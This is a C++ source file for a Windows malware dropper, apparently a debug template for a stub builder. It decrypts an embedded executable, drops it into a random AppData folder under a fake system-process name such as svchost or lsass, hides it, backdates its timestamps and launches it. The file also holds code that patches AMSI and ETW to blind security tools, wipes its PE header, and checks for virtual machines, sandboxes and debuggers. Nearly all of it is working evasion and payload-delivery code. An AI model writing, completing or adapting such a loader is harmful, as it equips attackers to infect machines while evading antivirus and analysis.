#include <windows.h>
#include <string>
#include <vector>
#include <fstream>
#include <random>
#include <shlobj.h>
#include <tlhelp32.h>
#include <cstdio>
#include <cstdarg>

#define DECRYPTION_KEY "DECRYPTION_KEY_PLACEHOLDER"

#define _DEBUG

// EMBEDDED_EXE_DATA_PLACEHOLDER

// PROTECTION_TOGGLES_START
// ANTI_DEBUG_TOGGLE
// ANTI_VM_TOGGLE
// ANTI_SANDBOX_TOGGLE
// BYPASS_AMSI_TOGGLE
// PATCH_ETW_TOGGLE
// PROTECTION_TOGGLES_END

// String encryption/decryption using DECRYPTION_KEY
std::string DecryptString(const std::string& encrypted) {
    std::string key = DECRYPTION_KEY;
    std::string decrypted;
    decrypted.reserve(encrypted.size() / 4); // Approximate size

    // Parse hex escape sequences (format: \x00\x5B...)
    for (size_t i = 0; i < encrypted.size(); ) {
        if (encrypted[i] == '\\' && i + 1 < encrypted.size() && encrypted[i + 1] == 'x') {
            // Parse hex byte
            if (i + 3 < encrypted.size()) {
                std::string hexByte = encrypted.substr(i + 2, 2);
                unsigned char byte = (unsigned char)strtol(hexByte.c_str(), nullptr, 16);
                // Subtract 1 to reverse the offset, then XOR
                byte = ((byte - 1) & 0xFF) ^ key[decrypted.size() % key.length()];
                decrypted += (char)byte;
                i += 4;
            } else {
                i++;
            }
        } else {
            i++;
        }
    }
    return decrypted;
}

// Encrypted strings (encrypted at build time by stub-builder.php)
namespace EncryptedStrings {
    // Registry strings
    const std::string REGISTRY_KEY_PATH = "ENCRYPTED_REGISTRY_KEY_PATH";
    const std::string REGISTRY_VALUE_AUTHENTICATION = "ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION";
    const std::string REGISTRY_VALUE_BUILD_ID = "ENCRYPTED_REGISTRY_VALUE_BUILD_ID";
    
    // DLL and function names
    const std::string NTDLL_DLL = "ENCRYPTED_NTDLL_DLL";
    const std::string AMSI_DLL = "ENCRYPTED_AMSI_DLL";
    const std::string ETW_EVENT_WRITE = "ENCRYPTED_ETW_EVENT_WRITE";
    const std::string AMSI_SCAN_BUFFER = "ENCRYPTED_AMSI_SCAN_BUFFER";
    
    // Authentication and Build ID
    const std::string AUTHENTICATION = "ENCRYPTED_AUTHENTICATION";
    const std::string BUILD_ID = "ENCRYPTED_BUILD_ID";
}

std::string XorStr(const std::vector<uint8_t>& bytes, uint8_t key) {
    std::string s;
    for (auto b : bytes) s += (char)(b ^ key);
    return s;
}

void PatchMem(void* address, const std::vector<uint8_t>& bytes) {
    DWORD oldProtect;
    VirtualProtect(address, bytes.size(), PAGE_EXECUTE_READWRITE, &oldProtect);
    memcpy(address, bytes.data(), bytes.size());
    VirtualProtect(address, bytes.size(), oldProtect, &oldProtect);
}

void BypassAMSI() {
    if (!enable_bypass_amsi) return;
    std::string sAmsi = DecryptString(EncryptedStrings::AMSI_DLL);
    HMODULE hAmsi = LoadLibraryA(sAmsi.c_str());
    if (hAmsi) {
        std::string sFunc = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
        void* pAmsiScanBuffer = (void*)GetProcAddress(hAmsi, sFunc.c_str());
        if (pAmsiScanBuffer) {
            // mov eax, 0x80070057; ret
            std::vector<uint8_t> patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; 
            PatchMem(pAmsiScanBuffer, patch);
        }
    }
}

void PatchETW() {
    if (!enable_patch_etw) return;
    std::string sNtdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    HMODULE hNtdll = LoadLibraryA(sNtdll.c_str());
    if (hNtdll) {
        std::string sFunc = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
        void* pEtwEventWrite = (void*)GetProcAddress(hNtdll, sFunc.c_str());
        if (pEtwEventWrite) {
            // xor eax, eax; ret
            std::vector<uint8_t> patch = { 0x33, 0xC0, 0xC3 };
            PatchMem(pEtwEventWrite, patch);
        }
    }
}

void wipe_pe_header() {
    LPVOID base = (LPVOID)GetModuleHandleA(nullptr);
    DWORD old = 0;
    VirtualProtect(base, 0x1000, PAGE_READWRITE, &old);
    memset(base, 0, 0x1000);
    VirtualProtect(base, 0x1000, old, &old);
}

bool IsVMOrSandbox() {
    if (enable_anti_vm) {
        SYSTEM_INFO si;
        GetSystemInfo(&si);
        if (si.dwNumberOfProcessors < 2) {
            return true;
        }

        MEMORYSTATUSEX ms;
        ms.dwLength = sizeof(ms);
        GlobalMemoryStatusEx(&ms);
        if (ms.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) {
            return true;
        }

        ULARGE_INTEGER freeBytes, totalBytes, totalFree;
        if (GetDiskFreeSpaceExA("C:\\", &freeBytes, &totalBytes, &totalFree)) {
             if (totalBytes.QuadPart < (60ULL * 1024 * 1024 * 1024)) {
                 return true; // < 60GB
             }
        }
    }
    
    if (enable_anti_sandbox) {
         int width = GetSystemMetrics(SM_CXSCREEN);
         int height = GetSystemMetrics(SM_CYSCREEN);
         if (width < 1024 || height < 768) {
             return true;
         }
    }
    return false;
}

bool IsDebuggerPresentCheck() {
    if (!enable_anti_debug) return false;
    return IsDebuggerPresent();
}

static bool check_ram() {
    MEMORYSTATUSEX ms{};
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    bool result = ms.ullTotalPhys >= 2ULL * 1024 * 1024 * 1024;
    return result;
}

static bool check_screen() {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    bool result = width > 800 || height > 600;
    return result;
}

static bool check_process_count() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return true;
    }
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    int n = 0;
    if (Process32FirstW(snap, &pe))
        do { n++; } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    bool result = n >= 30;
    return result;
}

bool is_safe_environment() {
    bool ram_ok = check_ram();
    bool screen_ok = check_screen();
    bool process_ok = check_process_count();
    bool result = ram_ok && screen_ok && process_ok;
    return result;
}

std::vector<uint8_t> DecryptExeData(const std::vector<uint8_t>& encryptedData, const std::string& key) {
    std::vector<uint8_t> decryptedData(encryptedData.size());
    for (size_t i = 0; i < encryptedData.size(); i++) {
        decryptedData[i] = encryptedData[i] ^ key[i % key.length()];
    }
    return decryptedData;
}

const std::vector<std::wstring> LegitimateNames = {
    L"svchost.exe",
    L"RuntimeBroker.exe",
    L"dllhost.exe",
    L"conhost.exe",
    L"SearchProtocolHost.exe",
    L"SearchFilterHost.exe",
    L"WmiPrvSE.exe",
    L"backgroundTaskHost.exe",
    L"taskhostw.exe",
    L"dwm.exe",
    L"fontdrvhost.exe",
    L"csrss.exe",
    L"LogonUI.exe",
    L"winlogon.exe",
    L"services.exe",
    L"lsass.exe",
    L"smss.exe",
    L"audiodg.exe",
    L"spoolsv.exe",
    L"SgrmBroker.exe",
    L"SecurityHealthService.exe",
    L"MemCompression.exe",
    L"MsMpEng.exe",
    L"dasHost.exe",
    L"SystemSettingsBroker.exe",
    L"sihost.exe",
    L"ctfmon.exe",
    L"explorer.exe",
    L"ShellExperienceHost.exe",
    L"StartMenuExperienceHost.exe",
    L"TextInputHost.exe",
    L"ApplicationFrameHost.exe",
    L"SearchApp.exe",
    L"SearchIndexer.exe",
    L"WidgetService.exe",
    L"MoUsoCoreWorker.exe",
    L"TrustedInstaller.exe",
    L"TiWorker.exe",
    L"wuauclt.exe",
    L"msiexec.exe",
    L"taskeng.exe",
    L"taskhost.exe",
    L"unsecapp.exe",
    L"WUDFHost.exe",
    L"CompPkgSrv.exe",
    L"CompatTelRunner.exe",
    L"DeviceCensus.exe",
    L"smartscreen.exe",
    L"NisSrv.exe",
    L"MpCmdRun.exe",
    L"SppExtComObj.exe",
    L"slui.exe",
    L"consent.exe",
    L"LockApp.exe",
    L"UserOOBEBroker.exe",
    L"PickerHost.exe",
    L"PhoneExperienceHost.exe",
    L"YourPhone.exe",
    L"Video.UI.exe",
    L"Calculator.exe",
    L"Narrator.exe",
    L"osk.exe",
    L"Magnify.exe",
    L"SnippingTool.exe",
    L"GameBar.exe",
    L"GameBarPresenceWriter.exe"
};

std::wstring GenerateRandomFilename() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> NameDis(0, LegitimateNames.size() - 1);
    std::uniform_int_distribution<> PatternDis(0, 6);
    
    std::wstring BaseName = LegitimateNames[NameDis(gen)];
    
    size_t dotPos = BaseName.find(L".exe");
    if (dotPos != std::wstring::npos) {
        BaseName = BaseName.substr(0, dotPos);
    }
    
    // Choose a legitimate-looking naming pattern
    int pattern = PatternDis(gen);
    switch (pattern) {
        case 0:
            // Use as-is (e.g., "svchost.exe")
            return BaseName + L".exe";
        case 1:
            // Add 32-bit suffix (e.g., "RuntimeBroker32.exe")
            return BaseName + L"32.exe";
        case 2:
            // Add 64-bit suffix (e.g., "RuntimeBroker64.exe")
            return BaseName + L"64.exe";
        case 3:
            // Add x86 suffix (e.g., "svchost_x86.exe")
            return BaseName + L"_x86.exe";
        case 4:
            // Add x64 suffix (e.g., "svchost_x64.exe")
            return BaseName + L"_x64.exe";
        case 5:
            // Add version suffix (e.g., "RuntimeBroker_v1.exe")
            return BaseName + L"_v1.exe";
        case 6:
            // Add version suffix (e.g., "RuntimeBroker_v2.exe")
            return BaseName + L"_v2.exe";
        default:
            return BaseName + L".exe";
    }
}

bool WriteAuthToRegistry(const std::string& auth) {
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION);
    
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKeyPath(size_needed);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKeyPath.data(), size_needed);
    
    int value_size_needed = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValueName(value_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValueName.data(), value_size_needed);
    
    HKEY hKey;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        wideKeyPath.data(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    
    if (result != ERROR_SUCCESS) {
        return false;
    }
    
    int auth_size_needed = MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideAuth(auth_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, auth.c_str(), -1, wideAuth.data(), auth_size_needed);
    
    result = RegSetValueExW(
        hKey,
        wideValueName.data(),
        0,
        REG_SZ,
        (const BYTE*)wideAuth.data(),
        (wideAuth.size() - 1) * sizeof(wchar_t)
    );
    
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

bool WriteBuildIDToRegistry(const std::string& BuildID) {
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID);
    
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideKeyPath(size_needed);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKeyPath.data(), size_needed);
    
    int value_size_needed = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideValueName(value_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValueName.data(), value_size_needed);
    
    HKEY hKey;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        wideKeyPath.data(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    
    if (result != ERROR_SUCCESS) {
        return false;
    }
    
    int build_size_needed = MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, NULL, 0);
    std::vector<wchar_t> wideBuildID(build_size_needed);
    MultiByteToWideChar(CP_UTF8, 0, BuildID.c_str(), -1, wideBuildID.data(), build_size_needed);
    
    result = RegSetValueExW(
        hKey,
        wideValueName.data(),
        0,
        REG_SZ,
        (const BYTE*)wideBuildID.data(),
        (wideBuildID.size() - 1) * sizeof(wchar_t)
    );
    
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

bool ExtractAndExecuteExe(const std::string& auth, const std::string& BuildID) {

    WriteAuthToRegistry(auth);
    WriteBuildIDToRegistry(BuildID);
    
    // Decrypt the embedded exe data
    std::string decryptionKey = DECRYPTION_KEY;
    std::vector<uint8_t> decryptedData = DecryptExeData(embedded_exe_data, decryptionKey);
    
    wchar_t localAppDataPath[MAX_PATH];
    HRESULT result = SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppDataPath);
    if (result != S_OK) {
        
        // Fallback to environment variable
        DWORD size = GetEnvironmentVariableW(L"LOCALAPPDATA", localAppDataPath, MAX_PATH);
        if (size == 0 || size > MAX_PATH) {
            return false;
        }
    }

    const std::vector<std::wstring> TargetDirectories = {
        L"Microsoft\\Windows\\Caches",
        L"Microsoft\\Windows\\Explorer",
        L"Microsoft\\Windows\\Templates",
        L"Microsoft\\Windows\\Themes",
        L"Microsoft\\Windows\\WER",
        L"Microsoft\\Windows\\History",
        L"Microsoft\\Windows\\INetCache",
        L"Microsoft\\Windows\\WebCache",
        L"Microsoft\\Windows\\AppCache",
        L"Microsoft\\Windows\\Notifications",
        L"Microsoft\\Edge\\User Data",
        L"Microsoft\\Edge\\User Data\\Default",
        L"Microsoft\\OneDrive\\logs",
        L"Microsoft\\OneDrive\\settings",
        L"Microsoft\\Teams\\Cache",
        L"Microsoft\\Windows Defender\\Scans",
        L"Google\\Chrome\\User Data",
        L"Google\\Chrome\\User Data\\Default",
        L"Google\\Update",
        L"Mozilla\\Firefox\\Profiles",
        L"Opera Software\\Opera Stable",
        L"BraveSoftware\\Brave-Browser\\User Data",
        L"Discord\\Cache",
        L"Discord\\Code Cache",
        L"Spotify\\Data",
        L"Spotify\\Storage",
        L"Adobe\\Acrobat\\DC",
        L"Adobe\\Common",
        L"Skype\\DataRv",
        L"Slack\\Cache",
        L"Zoom\\logs",
        L"Temp",
        L"NVIDIA Corporation",
        L"NVIDIA Corporation\\NvBackend",
        L"AMD\\CN",
        L"Intel\\ShaderCache",
        L"D3DSCache",
        L"Steam",
        L"Steam\\logs",
        L"EpicGamesLauncher\\Saved",
        L"Battle.net\\Cache",
        L"Riot Games\\Riot Client\\Logs",
        L"Electronic Arts\\EA Desktop\\Cache",
        L"Ubisoft Game Launcher\\logs"
    };

    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, TargetDirectories.size() - 1);
    
    std::wstring randomSubDir = TargetDirectories[dis(gen)];
    std::wstring finalDir = std::wstring(localAppDataPath) + L"\\" + randomSubDir;

    // SHCreateDirectoryExW creates the full path recursively if needed
    int dirResult = SHCreateDirectoryExW(NULL, finalDir.c_str(), NULL);
    if (dirResult != ERROR_SUCCESS && dirResult != ERROR_FILE_EXISTS && dirResult != ERROR_ALREADY_EXISTS) {
        // Fallback to Temp if creation fails
        wchar_t tempPath[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        finalDir = std::wstring(tempPath);
        // Remove trailing backslash if present to match behavior
        if (!finalDir.empty() && finalDir.back() == L'\\') {
            finalDir.pop_back();
        }
    }
    
    std::wstring RandomFilename = GenerateRandomFilename();
    std::wstring exePathStr = finalDir + L"\\" + RandomFilename;
    
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, exePathStr.c_str(), -1, NULL, 0, NULL, NULL);
    std::vector<char> narrowPath(size_needed);
    WideCharToMultiByte(CP_UTF8, 0, exePathStr.c_str(), -1, narrowPath.data(), size_needed, NULL, NULL);
    std::string narrowPathStr(narrowPath.data());

    std::ofstream file(narrowPathStr, std::ios::binary);
    if (!file.is_open()) {
        return false;
    }
    
    file.write(reinterpret_cast<const char*>(decryptedData.data()), decryptedData.size());
    file.close();
    
    if (!file.good()) {
        return false;
    }
    
    SetFileAttributesW(exePathStr.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_TEMPORARY);

    HANDLE hFile = CreateFileW(exePathStr.c_str(), FILE_WRITE_ATTRIBUTES, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        FILETIME ft;
        
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> yearDis(2018, 2020);
        std::uniform_int_distribution<> monthDis(1, 12);
        std::uniform_int_distribution<> dayDis(1, 28);
        std::uniform_int_distribution<> hourDis(1, 24);
        
        SYSTEMTIME st = {
            (WORD)yearDis(gen), 
            (WORD)monthDis(gen), 
            0, 
            (WORD)dayDis(gen), 
            (WORD)hourDis(gen),
            0, 0, 0
        };
        SystemTimeToFileTime(&st, &ft);
        SetFileTime(hFile, &ft, &ft, &ft);
        CloseHandle(hFile);
    }
    
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    
    si.dwFlags = STARTF_USESHOWWINDOW;
#ifdef _DEBUG
    si.wShowWindow = SW_SHOWNORMAL;
#else
    si.wShowWindow = SW_HIDE;
#endif
    
    BOOL success = CreateProcessW(
        exePathStr.c_str(),
        NULL,
        NULL,
        NULL,
        FALSE,
#ifdef _DEBUG
        0,
#else
        CREATE_NO_WINDOW,
#endif
        NULL,
        NULL,
        &si,
        &pi
    );
    
    if (!success) {
        DWORD error = GetLastError();
        DeleteFileW(exePathStr.c_str());
        return false;
    }
    
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    
    return true;
}

void SetupConsoleMode() {
    HANDLE hInput = GetStdHandle(STD_INPUT_HANDLE);
    if (hInput != INVALID_HANDLE_VALUE) {
        DWORD mode;
        if (GetConsoleMode(hInput, &mode)) {
            mode &= ~(ENABLE_MOUSE_INPUT | ENABLE_QUICK_EDIT_MODE);
            mode |= (ENABLE_EXTENDED_FLAGS | ENABLE_PROCESSED_INPUT | ENABLE_ECHO_INPUT);
            SetConsoleMode(hInput, mode);
        }
    }
    
    // Also configure output handle
    HANDLE hOutput = GetStdHandle(STD_OUTPUT_HANDLE);
    if (hOutput != INVALID_HANDLE_VALUE) {
        DWORD mode;
        if (GetConsoleMode(hOutput, &mode)) {
            mode |= ENABLE_VIRTUAL_TERMINAL_PROCESSING;
            SetConsoleMode(hOutput, mode);
        }
    }
}


bool IsParentProcessExplorer() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    
    DWORD currentPid = GetCurrentProcessId();
    DWORD parentPid = 0;
    
    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == currentPid) {
                parentPid = pe32.th32ParentProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    
    if (parentPid == 0) {
        return false;
    }
    
    // Check if parent is explorer.exe
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    bool isExplorer = false;
    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == parentPid) {
                std::wstring parentName = pe32.szExeFile;
                isExplorer = (wcscmp(pe32.szExeFile, L"explorer.exe") == 0);
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    return isExplorer;
}

void SleepObfuscated(DWORD milliseconds) {
    // Split sleep into smaller chunks to avoid detection
    DWORD chunkSize = 100;
    DWORD chunks = milliseconds / chunkSize;
    DWORD remainder = milliseconds % chunkSize;
    
    for (DWORD i = 0; i < chunks; i++) {
        Sleep(chunkSize);
        // Add some junk operations
        volatile int dummy = 0;
        for (int j = 0; j < 100; j++) {
            dummy += j;
        }
    }
    
    if (remainder > 0) {
        Sleep(remainder);
    }
}

#pragma comment(linker, "/SUBSYSTEM:CONSOLE /ENTRY:mainCRTStartup")

// Trace that survives a dead console: loader_debug.log next to the exe, else %TEMP%
static const std::wstring& LogPath() {
    static std::wstring path;
    if (!path.empty()) return path;

    wchar_t mod[MAX_PATH];
    DWORD n = GetModuleFileNameW(NULL, mod, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring m(mod);
        size_t slash = m.find_last_of(L'\\');
        if (slash != std::wstring::npos) {
            path = m.substr(0, slash + 1) + L"loader_debug.log";
        }
    }
    if (path.empty()) {
        wchar_t tmp[MAX_PATH];
        if (GetTempPathW(MAX_PATH, tmp) > 0) {
            path = std::wstring(tmp) + L"loader_debug.log";
        }
    }
    return path;
}

// Raw console write: independent of CRT stdio, works even if printf goes nowhere
static void RawLine(const char* text, int len) {
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;
    if (h == INVALID_HANDLE_VALUE || h == NULL)
        h = CreateFileA("CONOUT$", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE || h == NULL) return;
    if (!GetConsoleMode(h, &mode)) return;

    DWORD written = 0;
    WriteFile(h, text, (DWORD)len, &written, NULL);
    WriteFile(h, "\r\n", 2, &written, NULL);
}

static void Trace(const char* fmt, ...) {
    char buf[4096];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    int len = (n < (int)sizeof(buf)) ? n : (int)sizeof(buf) - 1;

    RawLine(buf, len);

    const std::wstring& path = LogPath();
    if (path.empty()) return;
    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD written = 0;
    SetFilePointer(h, 0, NULL, FILE_END);
    WriteFile(h, buf, (DWORD)len, &written, NULL);
    WriteFile(h, "\r\n", 2, &written, NULL);
    CloseHandle(h);
}

static void OpenDebugConsole() {
    // -mconsole builds already own a console; only attach when there is none.
    if (GetConsoleWindow() == NULL) {
        if (!AllocConsole()) {
            AttachConsole(ATTACH_PARENT_PROCESS);
        }
        if (GetConsoleWindow() != NULL) {
            FILE* fp = NULL;
            fp = freopen("CONOUT$", "w", stdout); (void)fp;
            fp = freopen("CONIN$", "r", stdin);   (void)fp;
            fp = freopen("CONOUT$", "w", stderr); (void)fp;
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    SetConsoleTitleW(L"DEBUG LOADER - Press Enter to Exit");
}

int main(int argc, char* argv[]);

static const char* kProbeTag = "probe-v3 | unpacked | unsigned";

// Earliest possible marker: runs before main, right after CRT init.
struct StartupProbe {
    StartupProbe() { Trace("[trace] static init reached (CRT started, before main) tag=%s", kProbeTag); }
};
static StartupProbe g_startupProbe;

int main(int argc, char* argv[]) {
    Trace("[trace] main() entered");
    Trace("[trace] log: %ls", LogPath().c_str());

    {
        char boxText[1024];
        snprintf(boxText, sizeof(boxText) - 1,
                  "%s\n\nmain() reached.\n\npayload: %u bytes\nlog: %ls\n\nIf you can read this, the exe loads and the CRT runs.",
                  kProbeTag, (unsigned)embedded_exe_data.size(), LogPath().c_str());
        boxText[sizeof(boxText) - 1] = 0;
        MessageBoxA(NULL, boxText, "DEBUG LOADER - START", MB_OK | MB_SETFOREGROUND | MB_TOPMOST | MB_ICONINFORMATION);
    }

    // Allocate console for debug output
    OpenDebugConsole();

    printf("=== DEBUG LOADER STARTED ===\n\n");

    // Skip protections in debug mode
    printf("[DEBUG] Skipping PatchETW, BypassAMSI, wipe_pe_header, and environment checks\n\n");

    // Decrypt and display strings
    printf("=== DECRYPTED STRINGS ===\n");
    
    std::string auth = DecryptString(EncryptedStrings::AUTHENTICATION);
    printf("AUTHENTICATION (owner_id): %s\n", auth.c_str());
    Trace("[trace] decrypted auth '%s'", auth.c_str());
    
    std::string BuildID = DecryptString(EncryptedStrings::BUILD_ID);
    printf("BUILD_ID: %s\n", BuildID.c_str());
    
    std::string keyPath = DecryptString(EncryptedStrings::REGISTRY_KEY_PATH);
    printf("REGISTRY_KEY_PATH: ");
    for (size_t i = 0; i < keyPath.length(); i++) {
        unsigned char c = keyPath[i];
        if (c == '\0') printf("\\0");
        else if (c == '\\') printf("\\\\");
        else if (c < 32 || c > 126) printf("\\x%02X", c);
        else printf("%c", c);
    }
    printf(" (length: %zu)\n", keyPath.length());
    Trace("[trace] key path length %u", (unsigned)keyPath.length());
    
    std::string valueAuth = DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION);
    printf("REGISTRY_VALUE_AUTHENTICATION: %s\n", valueAuth.c_str());
    
    std::string valueBuild = DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID);
    printf("REGISTRY_VALUE_BUILD_ID: %s\n", valueBuild.c_str());
    
    std::string ntdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    printf("NTDLL_DLL: %s\n", ntdll.c_str());
    
    std::string amsi = DecryptString(EncryptedStrings::AMSI_DLL);
    printf("AMSI_DLL: %s\n", amsi.c_str());
    
    std::string etw = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
    printf("ETW_EVENT_WRITE: %s\n", etw.c_str());
    
    std::string amsiScan = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
    printf("AMSI_SCAN_BUFFER: %s\n", amsiScan.c_str());
    
    printf("\n=== EMBEDDED EXE DATA ===\n");
    printf("Embedded exe data size: %zu bytes\n", embedded_exe_data.size());
    Trace("[trace] embedded payload %u bytes", (unsigned)embedded_exe_data.size());
    if (embedded_exe_data.empty()) {
        printf("[DEBUG] WARNING: payload vector is EMPTY - injection or build step failed\n");
        Trace("[trace] ERROR payload vector empty - placeholder was not replaced");
    }

    printf("\n=== WRITING TO REGISTRY ===\n");
    printf("Registry Path: HKEY_CURRENT_USER\\%s\n", keyPath.c_str());
    printf("Writing AUTHENTICATION to value '%s': %s\n", valueAuth.c_str(), auth.c_str());
    bool authResult = WriteAuthToRegistry(auth);
    printf("WriteAuthToRegistry result: %s\n", authResult ? "SUCCESS" : "FAILED");
    
    printf("Writing BUILD_ID to value '%s': %s\n", valueBuild.c_str(), BuildID.c_str());
    bool buildResult = WriteBuildIDToRegistry(BuildID);
    printf("WriteBuildIDToRegistry result: %s\n", buildResult ? "SUCCESS" : "FAILED");
    Trace("[trace] registry write auth=%d build=%d", (int)authResult, (int)buildResult);

    // Debug build exercises the same drop+launch path as the release loader,
    // otherwise a debug run proves nothing about the payload.
    printf("\n=== EXECUTING EMBEDDED STUB ===\n");
    Trace("[trace] calling ExtractAndExecuteExe");
    bool launched = false;
    if (!embedded_exe_data.empty()) {
        launched = ExtractAndExecuteExe(auth, BuildID);
    }
    DWORD launchError = launched ? 0 : GetLastError();
    printf("ExtractAndExecuteExe: %s (GetLastError=%lu)\n", launched ? "LAUNCHED" : "FAILED", (unsigned long)launchError);
    Trace("[trace] ExtractAndExecuteExe -> %d (GetLastError=%lu)", (int)launched, (unsigned long)launchError);

    printf("\nRun finished. Full trace: loader_debug.log next to the exe\n");
    Trace("[trace] done - holding window");

    {
        char boxText[1024];
        snprintf(boxText, sizeof(boxText) - 1,
                  "Stub launch: %s\nGetLastError: %lu\n\nregistry auth=%d build=%d\npayload: %u bytes",
                  launched ? "LAUNCHED" : "FAILED", (unsigned long)launchError,
                  (int)authResult, (int)buildResult, (unsigned)embedded_exe_data.size());
        boxText[sizeof(boxText) - 1] = 0;
        MessageBoxA(NULL, boxText, "DEBUG LOADER - RESULT", MB_OK | MB_SETFOREGROUND | MB_TOPMOST | MB_ICONINFORMATION);
    }

    HANDLE hConsoleIn = GetStdHandle(STD_INPUT_HANDLE);
    DWORD consoleMode = 0;
    if (hConsoleIn != INVALID_HANDLE_VALUE && hConsoleIn != NULL && GetConsoleMode(hConsoleIn, &consoleMode)) {
        printf("Press Enter to exit (auto-close in 20s)...\n");
        WaitForSingleObject(hConsoleIn, 20000);
    } else {
        Sleep(20000);
    }

    FreeConsole();
    return launched ? 0 : 1;
}